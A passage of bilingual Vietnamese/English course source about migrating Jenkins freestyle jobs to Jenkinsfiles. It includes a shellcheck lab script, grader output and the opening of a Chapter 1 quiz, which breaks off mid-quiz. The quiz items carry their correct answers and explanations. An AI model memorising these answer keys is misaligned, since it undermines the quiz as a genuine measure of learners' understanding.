<p>Mỗi thẻ cấu hình của job freestyle có một chỗ trong Jenkinsfile:</p>
<table><thead><tr><th>Trong config.xml</th><th>Trong Jenkinsfile.build</th></tr></thead><tbody>
<tr><td><code>assignedNode</code> = <code>linux</code></td><td><code>agent { label 'linux' }</code></td></tr>
<tr><td><code>numToKeep</code> = 10</td><td><code>buildDiscarder(logRotator(numToKeepStr: '10'))</code> trong <code>options</code></td></tr>
<tr><td><code>concurrentBuild</code> = false</td><td><code>disableConcurrentBuilds()</code> trong <code>options</code>, để giữ hành vi cũ</td></tr>
<tr><td><code>SCMTrigger</code> spec <code>H/5 * * * *</code></td><td><code>pollSCM('H/5 * * * *')</code> trong <code>triggers</code></td></tr>
<tr><td><code>Shell</code> command</td><td><code>sh 'ci/build.sh'</code>: ô lệnh thành một tệp trong repo</td></tr>
<tr><td><code>ArtifactArchiver</code> + <code>onlyIfSuccessful</code></td><td><code>archiveArtifacts artifacts: '*.tgz'</code> trong <code>post { success { … } }</code></td></tr>
</tbody></table>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  options {
    buildDiscarder(logRotator(numToKeepStr: '10'))
    disableConcurrentBuilds()
  }
  triggers {
    pollSCM('H/5 * * * *')
  }
  stages {
    stage('Build') {
      steps {
        sh 'ci/build.sh'
      }
    }
  }
  post {
    success {
      archiveArtifacts artifacts: '*.tgz'
    }
  }
}</code></pre>
<pre><code class="language-bash">#!/usr/bin/env bash
set -euo pipefail
cd "$WORKSPACE"
npm ci
npm test
tar czf "labflow-$BUILD_NUMBER.tgz" src package.json</code></pre>
<p><strong>Lưu ý về <code>pollSCM</code> và checkout:</strong> <code>pollSCM(…)</code> chỉ có tác dụng khi job lấy Jenkinsfile từ SCM (Multibranch hoặc "Pipeline script from SCM"), vì khi đó mới có kho để thăm dò. Ở bước thử dán inline vào ô "Pipeline script" bên dưới, nó chưa làm gì, và ở đó cũng không có checkout nào (vì vậy lệnh thử không dùng tệp trong repo).</p>
<p>Đây là Groovy do bài viết theo trang <a href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">Pipeline Syntax</a>, không chạy trong bài vì máy soạn không có Jenkins. Thứ chạy thật là việc soát ô shell. Lưu <code>lab15/04-shellcheck.mjs</code>:</p>
<pre><code class="language-javascript">// Lấy ô shell của labflow-build ra tệp rồi cho shellcheck soát; so với bản đã sửa.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import { docKho } from './doc-kho.mjs';

fs.mkdirSync('tmp', { recursive: true });
const goc = docKho('kho-cu').jobs.find((j) =&gt; j.ten === 'labflow-build').lenh;
fs.writeFileSync('tmp/build-goc.sh', goc + '&#92;n');

function soat(tep, them = []) {
  try {
    const ra = execFileSync('shellcheck', [...them, tep], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });
    return ra || '(không có cảnh báo)';
  } catch (e) { return String(e.stdout); }
}
console.log('--- ô shell lấy từ config.xml (shellcheck -s bash)');
console.log(soat('tmp/build-goc.sh', ['-s', 'bash']).trimEnd());
console.log('--- ci/build.sh đã sửa');
console.log(soat(process.argv[2] ?? 'ci/build.sh').trimEnd());</code></pre>
<p>Chạy <code>node 04-shellcheck.mjs ci/build.sh</code>. Output thật (shellcheck 0.11.0): ô lệnh gốc có hai cảnh báo thật, bản đã sửa thì sạch.</p>
<div class="out">--- ô shell lấy từ config.xml (shellcheck -s bash)

In tmp/build-goc.sh line 1:
cd $WORKSPACE
^-----------^ SC2164 (warning): Use 'cd ... || exit' or 'cd ... || return' in case cd fails.
   ^--------^ SC2086 (info): Double quote to prevent globbing and word splitting.

Did you mean:
cd "$WORKSPACE" || exit


In tmp/build-goc.sh line 4:
tar czf labflow-$BUILD_NUMBER.tgz src package.json
                ^-----------^ SC2086 (info): Double quote to prevent globbing and word splitting.

Did you mean:
tar czf labflow-"$BUILD_NUMBER".tgz src package.json

For more information:
  https://www.shellcheck.net/wiki/SC2164 -- Use 'cd ... || exit' or 'cd ... |...
  https://www.shellcheck.net/wiki/SC2086 -- Double quote to prevent globbing ...
--- ci/build.sh đã sửa
(không có cảnh báo)</div>
<p>Cuối cùng chạy bộ chấm trên thư mục có cả <code>kiem-ke.mjs</code> lời giải, <code>Jenkinsfile.build</code> và <code>ci/build.sh</code>. Output thật:</p>
<div class="out"> 1.00 / 1.0  Đếm đúng 6 job và 3 node
 2.00 / 2.0  Nơi chạy của 6 job
 1.50 / 1.5  chay-tren-controller đúng tập job
 1.50 / 1.5  nhan-mo-coi đúng tập job
 2.00 / 2.0  bi-mat-thang đúng, không báo nhầm job dùng credentials
 1.00 / 1.0  da-tat, khong-gioi-han-lich-su, chay-chong-deploy
 1.00 / 1.0  Jenkinsfile.build khớp config.xml (6 ý) + ci/build.sh qua shellcheck
TỔNG: 10.00 / 10</div>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> tạo job Pipeline tên <code>lab15-build</code>, dán Jenkinsfile.build vào ô "Pipeline script" nhưng tạm đổi dòng <code>sh 'ci/build.sh'</code> thành <code>sh 'hostname &amp;&amp; touch thu.tgz'</code> (repo thử chưa có <code>ci/build.sh</code>, và <code>archiveArtifacts</code> mặc định báo lỗi nếu không có tệp khớp mẫu). Bấm Build Now. Trong Console Output có dòng dạng "Running on tên-agent in …", rồi tên máy, rồi bước lưu artifact. <strong>Đạt khi:</strong> tên agent là máy mang nhãn <code>linux</code>, không phải built-in node, và <code>thu.tgz</code> xuất hiện ở danh sách artifact của build.</p></div>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>node kiem-ke.mjs kho-that</code> trên cấu hình thật của lab và ghi vào giấy ba điều nguy nhất bạn thấy, hoặc ghi "chưa có job nào" nếu lab còn trống.</li>
<li>Trong <code>kho-cu/jobs/labflow-deploy-prod/config.xml</code>, đổi <code>concurrentBuild</code> thành <code>false</code> rồi chạy lại <code>hang-doi.mjs</code>. Đoán trước dòng nào đổi. Rồi hoàn tác.</li>
<li>Sửa <code>nodes/agent-linux-2/config.xml</code> để nhãn là <code>linux windows</code>, chạy lại <code>kiem-ke.mjs</code> và <code>hang-doi.mjs</code>. Dòng <code>labflow-win-installer</code> đổi thế nào, và vì sao đó là sửa sai? Rồi hoàn tác.</li>
<li>Thêm luật thứ bảy ở phần Thử thách và chạy bộ chấm (sau khi đã hoàn tác bước 3): điểm có đổi không?</li>
<li>Tự kiểm ca báo nhầm của <code>nhan-mo-coi</code>: trong <code>kho-cu/jobs/labflow-win-installer/config.xml</code> đổi <code>assignedNode</code> từ <code>windows</code> thành <code>agent-linux-1</code> (tên một node có thật, nên Jenkins chạy được job này), chạy lại <code>kiem-ke.mjs</code> và <code>hang-doi.mjs</code>. Cả hai vẫn báo mồ côi/KẸT, dù Jenkins thật sẽ cho chạy. Đó là ca báo nhầm duy nhất của luật này: tên node cũng là một nhãn mà <code>khopNhan</code> chưa tính. Rồi hoàn tác.</li>
<li>Viết ba dòng đầu cho <code>docs/ban-do-job.md</code> của đề tài bạn.</li>
</ol><p><strong>Đạt khi:</strong> bước 2 cho thấy dòng chạy chồng biến mất; bước 3 làm <code>win-installer</code> chạy được trên một máy Linux mà nó không thể chạy thật (nên bạn hiểu vì sao "sửa cho hết kẹt" không phải lúc nào cũng đúng); bước 4 điểm vẫn 10 vì luật thêm không nằm trong rubric (điều này chỉ đúng khi bạn đã hoàn tác bước 3: nếu để nguyên <code>linux windows</code>, <code>labflow-win-installer</code> hết là nhãn mồ côi và mục <code>nhan-mo-coi</code> lệch đáp án); bước 5 cho thấy bản đồ sai ở đúng một chỗ có tên.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Inventory (kiểm kê)</span><span class="v">Đi một vòng ghi lại có gì, ở đâu, giữ bí mật nào, trước khi sửa bất cứ thứ gì.</span></div>
<div class="kv"><span class="k">Freestyle job (job cấu hình bằng giao diện)</span><span class="v">Job Jenkins lưu trong <code>config.xml</code>, không nằm trong repo.</span></div>
<div class="kv"><span class="k">Built-in node (máy controller làm việc)</span><span class="v">Node chạy ngay trên controller; nên có 0 executor.</span></div>
<div class="kv"><span class="k">Label expression (biểu thức nhãn)</span><span class="v">Điều kiện chọn máy như <code>linux &amp;&amp; docker</code>.</span></div>
<div class="kv"><span class="k">Orphan label (nhãn mồ côi)</span><span class="v">Nhãn job đòi mà không máy nào có; job nằm hàng đợi mãi.</span></div>
<div class="kv"><span class="k">Exclusive mode (chế độ độc quyền)</span><span class="v">Node chỉ nhận job đòi đúng nhãn của nó.</span></div>
<div class="kv"><span class="k">Rubric (bảng tiêu chí chấm)</span><span class="v">Ở đây là chương trình chấm bạn 10 điểm.</span></div>
<div class="kv"><span class="k">Milestone (mốc)</span><span class="v">Phần dự án xuyên suốt nộp sau mỗi chương.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Với một Jenkins thừa kế, việc đầu là kiểm kê: đọc cấu hình, lập bản đồ, xếp rủi ro; sửa là việc sau.</li>
<li>Năm chỗ nguy hay gặp nằm ngay trong <code>config.xml</code>: chạy trên controller, nhãn mồ côi, bí mật viết thẳng, lịch sử không giới hạn, deploy chạy chồng.</li>
<li>Mô phỏng hàng đợi cho thấy hình dạng của vấn đề, nhưng không thay được số đo từ Jenkins thật.</li>
<li>Sửa cho an toàn có giá (executor, thời gian chờ); biết cái giá thì mới quyết được.</li>
<li>Khi chuyển job freestyle sang Jenkinsfile, đưa ô shell vào tệp trong repo và cho shellcheck soát.</li>
<li>Mốc dự án 1 là bản đồ job hiện có của đề tài bạn: nền cho mọi mốc sau.</li>
</ul>

<h3>Nguồn và đọc thêm</h3>
<a class="link-card" href="https://www.jenkins.io/doc/book/glossary/" target="_blank" rel="noopener">
  <span class="lc-ico">📖</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Glossary</span><span class="lc-sub">Job, build, node, executor, label theo đúng định nghĩa của Jenkins; các quy tắc mà mô phỏng hàng đợi bám theo.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">agent, options, triggers, post: các chỉ thị dùng trong Jenkinsfile.build.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/controller-isolation/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Controller Isolation</span><span class="lc-sub">Vì sao build không nên chạy trên built-in node.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/system-administration/backing-up/" target="_blank" rel="noopener">
  <span class="lc-ico">💾</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Backing-up</span><span class="lc-sub">JENKINS_HOME có gì và cần giữ gì.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/remote-access-api/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Remote Access API</span><span class="lc-sub">Tạo API token và dùng JSON API với ?tree=.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Advisory 2024-01-24 (CVE-2024-23897)</span><span class="lc-sub">Chính dự án mô tả lỗ hổng đọc tệp qua CLI.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/migration/jenkins/" target="_blank" rel="noopener">
  <span class="lc-ico">🔁</span>
  <span class="lc-body"><span class="lc-title">GitLab — Migrate from Jenkins</span><span class="lc-sub">Hướng dẫn chuyển từ Jenkins do chính GitLab viết, hữu ích khi lập bản đồ.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions" target="_blank" rel="noopener">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">GitHub Actions documentation</span><span class="lc-sub">Để đối chiếu ngược với workflow gốc.</span></span>
</a>
<a class="link-card" href="https://github.com/rhysd/actionlint" target="_blank" rel="noopener">
  <span class="lc-ico">✅</span>
  <span class="lc-body"><span class="lc-title">actionlint</span><span class="lc-sub">Công cụ soát workflow dùng trên repo-mau.</span></span>
</a>
<a class="link-card" href="https://shellcheck.net/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">ShellCheck</span><span class="lc-sub">Công cụ soát shell đã xem ô lệnh của labflow-build.</span></span>
</a>
</div>
`,
    },
    {
      title: "1.6 — Chapter 1 quiz|||1.6 — Kiểm tra Chương 1",
      slug: "jgc-1-6-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu tình huống về workspace còn sót, when branch, biểu thức label, agent nối qua WebSocket, luật dọn lịch sử build, bản sao lưu chứa khoá, build chạy chồng và thứ tự đặt controller về 0 executor.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 1 · Quiz 1.6</span>
<h2>You understand Jenkins when you can say where a build runs, what it leaves behind and who can read it</h2>
<p class="lead">Eight questions on the five lessons of Chapter 1, in lesson order. They are small situations from the first weeks of an inherited Jenkins: a green build that proves nothing, a stage that is always skipped, a build that waits, a backup that leaks, a deploy that overlaps itself.</p>
<div class="callout ok"><p>You have 12 minutes. Aim for 7 out of 8. Answer first without opening the lessons. Then read every explanation, including the ones for questions you got right: the wrong options are the mistakes people really make.</p></div>
<h3>Self-check before you start</h3>
<ul>
<li>I can say why a build can be green on a leftover workspace (the working folder a build keeps on the agent), and how to find out.</li>
<li>I can say when a <code>when { branch }</code> condition can match at all.</li>
<li>I can read a label expression such as <code>linux &amp;&amp; !docker</code> and say which nodes it allows, and why a build waits.</li>
<li>I can choose between an SSH agent and an inbound agent (one that calls the controller) when only one side can open a connection.</li>
<li>I can list which builds a log rotation rule keeps, including the ones it never deletes.</li>
<li>I can say what is dangerous about a copy of JENKINS_HOME, and what changes when I port a freestyle job to a Jenkinsfile.</li>
</ul>
<h3>Review the thread of the chapter</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1.1</span><span class="lz-t">Same words, new meaning</span><span class="lz-d">What carries over from GitHub Actions and what does not. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-1-neu-da-hoc-gha">Lesson 1.1</a>.</span></div>
<div class="lz-step"><span class="lz-k">1.2</span><span class="lz-t">Who runs the build</span><span class="lz-d">Controller, agent, executor, label and the queue. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">Lesson 1.2</a>.</span></div>
<div class="lz-step"><span class="lz-k">1.3</span><span class="lz-t">What Jenkins remembers</span><span class="lz-d">JENKINS_HOME: jobs, history, secrets, backups. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">Lesson 1.3</a>.</span></div>
<div class="lz-step"><span class="lz-k">1.4</span><span class="lz-t">Where the pipeline lives</span><span class="lz-d">Freestyle in the UI, Jenkinsfile in Git, multibranch. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">Lesson 1.4</a>.</span></div>
<div class="lz-step"><span class="lz-k">1.5</span><span class="lz-t">Inventory first</span><span class="lz-d">Map an old Jenkins before touching it. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-5-lab">Lab 1</a>.</span></div>
</div>
<h3>Which lesson each question tests</h3>
<table>
<thead><tr><th>Question</th><th>Topic</th><th>Lesson to reread</th></tr></thead>
<tbody>
<tr><td>1</td><td>Green build on a leftover workspace</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-1-neu-da-hoc-gha">1.1</a></td></tr>
<tr><td>2</td><td>A skipped Deploy stage and <code>BRANCH_NAME</code></td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-1-neu-da-hoc-gha">1.1</a></td></tr>
<tr><td>3</td><td>Label expression and the queue</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">1.2</a></td></tr>
<tr><td>4</td><td>Which side opens the connection</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">1.2</a></td></tr>
<tr><td>5</td><td>What log rotation keeps</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a></td></tr>
<tr><td>6</td><td>A backup with the keys inside</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a></td></tr>
<tr><td>7</td><td>Concurrent builds after a port</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">1.4</a></td></tr>
<tr><td>8</td><td>Order of safe changes on an old Jenkins</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-5-lab">1.5</a> and <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">1.2</a></td></tr>
</tbody>
</table>
<div class="pitfall co-tieu-de"><p><strong>Trap — "the safe-looking change is the safe change".</strong> Several wrong options sound careful: set the controller to zero executors at once, trust encrypted values, rely on a stage that never ran. Before choosing, ask what the change does to the builds that are queued right now, and who can still read the result.</p></div>
<p>For cuongthai.com (one VPS, Docker Compose and a deploy script run by hand), nothing here means installing Jenkins. The habits still apply: a check that never fails proves nothing, and two deploys must not overlap. cuongthai.com learned the second one on 03/07/2026, with another tool.</p>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">Look up Pipeline script from SCM, multibranch and the BRANCH_NAME variable after the quiz.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Security</span><span class="lc-sub">Look up controller isolation, secrets and backups after the quiz.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 1 · Kiểm tra 1.6</span>
<h2>Bạn hiểu Jenkins khi nói được build chạy ở đâu, để lại gì và ai đọc được nó</h2>
<p class="lead">Tám câu về năm bài của Chương 1, theo thứ tự bài. Đó là những tình huống nhỏ của vài tuần đầu khi nhận một Jenkins có sẵn: build xanh mà không chứng minh gì, stage (chặng) lúc nào cũng bị bỏ qua, build đứng chờ, bản sao lưu làm lộ bí mật, lượt deploy (triển khai) chạy chồng lên chính nó.</p>
<div class="callout ok"><p>Bạn có 12 phút. Hãy nhắm 7/8. Trả lời trước, chưa mở lại bài. Sau đó đọc hết phần giải thích, kể cả câu đã làm đúng: các phương án sai chính là những lỗi người ta hay mắc thật.</p></div>
<h3>Tự kiểm trước khi làm</h3>
<ul>
<li>Tôi giải thích được vì sao build có thể xanh nhờ workspace (thư mục làm việc build giữ lại trên agent) còn sót, và cách kiểm tra.</li>
<li>Tôi biết khi nào điều kiện <code>when { branch }</code> có thể khớp được.</li>
<li>Tôi đọc được một biểu thức label (nhãn) như <code>linux &amp;&amp; !docker</code>, nói được node (máy) nào hợp lệ, và vì sao build phải chờ.</li>
<li>Tôi chọn được giữa agent nối bằng SSH và agent inbound (agent tự gọi controller) khi chỉ một phía mở được kết nối.</li>
<li>Tôi liệt kê được những build mà luật dọn lịch sử giữ lại, kể cả những build nó không bao giờ xoá.</li>
<li>Tôi nói được một bản sao JENKINS_HOME nguy ở chỗ nào, và điều gì đổi khi chuyển job freestyle sang Jenkinsfile.</li>
</ul>
<h3>Ôn lại mạch của chương</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1.1</span><span class="lz-t">Cùng chữ, khác nghĩa</span><span class="lz-d">Cái gì mang từ GitHub Actions sang được, cái gì không. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-1-neu-da-hoc-gha">Bài 1.1</a>.</span></div>
<div class="lz-step"><span class="lz-k">1.2</span><span class="lz-t">Ai chạy build</span><span class="lz-d">Controller, agent, executor (suất chạy), label và hàng đợi. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">Bài 1.2</a>.</span></div>
<div class="lz-step"><span class="lz-k">1.3</span><span class="lz-t">Jenkins nhớ gì</span><span class="lz-d">JENKINS_HOME: job, lịch sử, bí mật, sao lưu. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">Bài 1.3</a>.</span></div>
<div class="lz-step"><span class="lz-k">1.4</span><span class="lz-t">Pipeline nằm ở đâu</span><span class="lz-d">Freestyle trên giao diện, Jenkinsfile trong Git, multibranch. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">Bài 1.4</a>.</span></div>
<div class="lz-step"><span class="lz-k">1.5</span><span class="lz-t">Kiểm kê trước</span><span class="lz-d">Vẽ bản đồ một Jenkins cũ trước khi đụng vào. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-5-lab">Lab chương 1</a>.</span></div>
</div>
<h3>Mỗi câu kiểm bài nào</h3>
<table>
<thead><tr><th>Câu</th><th>Chủ đề</th><th>Bài nên đọc lại</th></tr></thead>
<tbody>
<tr><td>1</td><td>Build xanh nhờ workspace còn sót</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-1-neu-da-hoc-gha">1.1</a></td></tr>
<tr><td>2</td><td>Stage Deploy bị bỏ qua và <code>BRANCH_NAME</code></td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-1-neu-da-hoc-gha">1.1</a></td></tr>
<tr><td>3</td><td>Biểu thức label và hàng đợi</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">1.2</a></td></tr>
<tr><td>4</td><td>Phía nào mở kết nối</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">1.2</a></td></tr>
<tr><td>5</td><td>Luật dọn lịch sử giữ gì</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a></td></tr>
<tr><td>6</td><td>Bản sao lưu có kèm khoá</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a></td></tr>
<tr><td>7</td><td>Chạy chồng sau khi chuyển job</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">1.4</a></td></tr>
<tr><td>8</td><td>Thứ tự đổi an toàn trên Jenkins cũ</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-5-lab">1.5</a> và <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">1.2</a></td></tr>
</tbody>
</table>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "thay đổi trông an toàn thì là thay đổi an toàn".</strong> Nhiều phương án sai nghe rất thận trọng: đặt controller về 0 executor ngay, tin vào giá trị đã mã hoá, trông vào một stage chưa từng chạy. Trước khi chọn, hãy hỏi thay đổi đó làm gì với những build đang nằm trong hàng đợi lúc này, và ai vẫn đọc được kết quả.</p></div>
<p>Với cuongthai.com (một VPS, Docker Compose và script deploy chạy tay), không câu nào bắt bạn phải cài Jenkins. Thói quen thì vẫn dùng được: chốt kiểm không bao giờ đỏ thì không chứng minh gì, và hai lượt deploy không được chồng nhau. cuongthai.com đã học điều thứ hai vào ngày 03/07/2026, với một công cụ khác.</p>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">Làm xong thì tra lại Pipeline script from SCM, multibranch và biến BRANCH_NAME.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Security</span><span class="lc-sub">Làm xong thì tra lại cách cô lập controller, bí mật và sao lưu.</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "Jenkins build #12 is green. By mistake, someone deleted the line sh 'npm run build' from the Jenkinsfile. The Test stage only runs: test -f build/app.js. Build #11, on the same agent, did create that file. Why is #12 still green?|||Build #12 của Jenkins xanh. Có người lỡ xoá dòng sh 'npm run build' khỏi Jenkinsfile. Stage Test chỉ chạy: test -f build/app.js. Build #11 trên cùng agent (máy làm việc) đã tạo tệp đó. Vì sao #12 vẫn xanh?",
            "options": [
              "Jenkins reuses the Build stage result of #11, because the two commits look alike|||Jenkins dùng lại kết quả stage Build của #11, vì hai commit trông giống nhau",
              "The workspace on the agent still holds build/app.js from #11, so the check passes on a leftover|||Workspace trên agent vẫn còn build/app.js của #11, nên phép kiểm qua nhờ đồ còn sót",
              "test -f always returns 0 inside an sh step, so this check can never fail|||test -f luôn trả mã 0 trong một bước sh, nên phép kiểm này không bao giờ hỏng",
              "A removed step is marked as skipped, and skipped steps count as passed|||Bước bị xoá được đánh dấu là bỏ qua, và bước bị bỏ qua được tính là đạt"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "By default a workspace is kept between builds on the same agent. build/app.js from #11 was still there, so test -f succeeded and the broken pipeline looked fine. The same check fails on a clean workspace (exit code 1 in the run we made for this quiz). Fix: clean the workspace at the start or end of the pipeline, or use a disposable agent. Jenkins does not reuse stage results, and test -f does return 1 when the file is missing.|||Mặc định, workspace được giữ lại giữa các build trên cùng một agent. build/app.js của #11 vẫn còn, nên test -f thành công và pipeline hỏng trông như ổn. Cùng phép kiểm đó hỏng ngay trên workspace sạch (mã thoát 1 trong lần chạy thử làm cho bài này). Cách sửa: dọn workspace ở đầu hoặc cuối pipeline, hoặc dùng agent dùng một lần. Jenkins không dùng lại kết quả stage, và test -f trả 1 khi tệp không có."
          },
          {
            "question": "You click Build Now on branch main. The job is a plain Pipeline job (Pipeline script from SCM), not Multibranch. The Jenkinsfile has stage('Deploy') { when { branch 'main' } ... }. The console says the Deploy stage was skipped. Why?|||Bạn bấm Build Now trên nhánh main. Job là Pipeline thường (Pipeline script from SCM), không phải Multibranch. Jenkinsfile có stage('Deploy') { when { branch 'main' } ... }. Console báo stage Deploy bị bỏ qua. Vì sao?",
            "options": [
              "Deploy needs its own agent block, otherwise Jenkins skips the stage|||Deploy cần khối agent riêng, nếu không Jenkins bỏ qua stage đó",
              "Any stage called Deploy is skipped until a person approves it with input|||Stage tên Deploy luôn bị bỏ qua cho tới khi có người duyệt bằng input",
              "branch compares with BRANCH_NAME, which only Multibranch jobs set, so here it never matches|||branch so với BRANCH_NAME, biến chỉ job Multibranch đặt, nên ở đây nó không bao giờ khớp",
              "The main branch has no Jenkinsfile of its own, so Jenkins reads an older copy|||Nhánh main không có Jenkinsfile riêng, nên Jenkins đọc một bản cũ"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "The branch condition works on the branch name that Multibranch Pipeline sets. A plain Pipeline job has no such name, so the condition is false on every branch, main included, and Deploy is skipped without any error. The fix is to run it as Multibranch, or to write a condition on a value your job really has. A skipped stage does not need an agent or an approval to be skipped.|||Điều kiện branch dựa vào tên nhánh do Multibranch Pipeline đặt. Job Pipeline thường không có tên đó, nên điều kiện sai trên mọi nhánh, kể cả main, và Deploy bị bỏ qua mà không báo lỗi nào. Cách sửa: chạy nó dưới dạng Multibranch, hoặc viết điều kiện theo một giá trị job của bạn thật sự có. Stage bị bỏ qua thì không liên quan tới việc có agent hay có duyệt hay không."
          },
          {
            "question": "Nodes: built-in (0 executors, no linux label; its default label is just \"built-in\"); agent1 (label linux, 1 executor, busy); agent2 (labels linux and docker, 2 free executors); may-win (label windows, 1 free executor). A stage asks for agent { label 'linux && !docker' }. What happens?|||Các node: built-in (0 executor, không có nhãn linux; nhãn mặc định của nó chỉ là \"built-in\"); agent1 (nhãn linux, 1 executor, đang bận); agent2 (nhãn linux và docker, 2 executor trống); may-win (nhãn windows, 1 executor trống). Một stage đòi agent { label 'linux && !docker' }. Chuyện gì xảy ra?",
            "options": [
              "It waits in the queue until agent1 is free, the only node the expression allows|||Nó chờ trong hàng đợi tới khi agent1 rảnh, node duy nhất biểu thức này cho phép",
              "It runs on agent2, because that node has linux and two free executors|||Nó chạy trên agent2, vì node đó có linux và hai executor trống",
              "It runs on may-win, because that node is free and has no docker label|||Nó chạy trên may-win, vì node đó đang rảnh và không có nhãn docker",
              "It runs on the built-in node, the fallback when no node is free|||Nó chạy trên built-in node, chỗ dự phòng khi không node nào rảnh"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "The expression means: has linux AND does not have docker. agent2 has docker, may-win has no linux, built-in has no linux. Only agent1 qualifies and it is busy, so the build waits. Free executors on other nodes do not count, and a built-in node with 0 executors cannot take it. Waiting is the normal answer here, not a failure.|||Biểu thức nghĩa là: có linux VÀ không có docker. agent2 có docker, may-win không có linux, built-in không có linux. Chỉ agent1 hợp lệ mà nó đang bận, nên build chờ. Executor trống ở node khác không được tính, và built-in node với 0 executor không nhận được. Chờ ở đây là hành vi bình thường, không phải lỗi."
          },
          {
